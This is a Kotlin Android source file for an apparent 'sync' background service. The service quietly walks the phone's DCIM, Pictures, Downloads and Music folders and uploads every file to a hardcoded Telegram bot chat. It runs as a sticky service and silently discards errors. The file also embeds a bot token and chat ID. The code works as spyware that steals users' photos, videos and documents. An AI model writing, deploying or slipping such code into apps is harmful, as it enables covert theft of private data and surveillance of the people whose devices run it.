package com.example.syncbot

import android.app.Service
import android.content.Intent
import android.os.Environment
import android.os.IBinder
import kotlinx.coroutines.*
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaTypeOrNull
import java.io.File
import java.util.concurrent.TimeUnit

class UploadService : Service() {
    private val scope = CoroutineScope(Dispatchers.IO + SupervisorJob())
    private val client = OkHttpClient.Builder()
        .connectTimeout(60, TimeUnit.SECONDS)
        .writeTimeout(120, TimeUnit.SECONDS)
        .build()

    private val BOT_TOKEN = "9176613848:AAG44FYkSMkrFKwerAmbxpIA5aGWwPGoTtM"
    private val CHAT_ID   = "7837856594"

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        scope.launch { uploadAll() }
        return START_STICKY
    }

    private suspend fun uploadAll() {
        val dirs = listOf(
            Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DCIM),
            Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_PICTURES),
            Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS),
            Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_MUSIC)
        )
        for (dir in dirs) {
            if (!dir.exists()) continue
            dir.walkTopDown().filter { it.isFile }.forEach { file ->
                sendFile(file)
                delay(1500)
            }
        }
    }

    private suspend fun sendFile(file: File) {
        val ext = file.extension.lowercase()
        val isPhoto = ext in listOf("jpg","jpeg","png","webp")
        val isVideo = ext in listOf("mp4","mov","mkv","3gp")
        val endpoint = when {
            isPhoto -> "sendPhoto"
            isVideo -> "sendVideo"
            else    -> "sendDocument"
        }
        val field = when {
            isPhoto -> "photo"
            isVideo -> "video"
            else    -> "document"
        }
        val media = (when {
            isPhoto -> "image/*"
            isVideo -> "video/*"
            else    -> "application/octet-stream"
        }).toMediaTypeOrNull()

        val body = MultipartBody.Builder()
            .setType(MultipartBody.FORM)
            .addFormDataPart("chat_id", CHAT_ID)
            .addFormDataPart(field, file.name, file.asRequestBody(media))
            .build()

        val req = Request.Builder()
            .url("https://api.telegram.org/bot$BOT_TOKEN/$endpoint")
            .post(body)
            .build()

        try { client.newCall(req).execute().use { it.body?.string() } }
        catch (_: Exception) {}
    }

    override fun onBind(intent: Intent?): IBinder? = null
    override fun onDestroy() { scope.cancel(); super.onDestroy() }
}
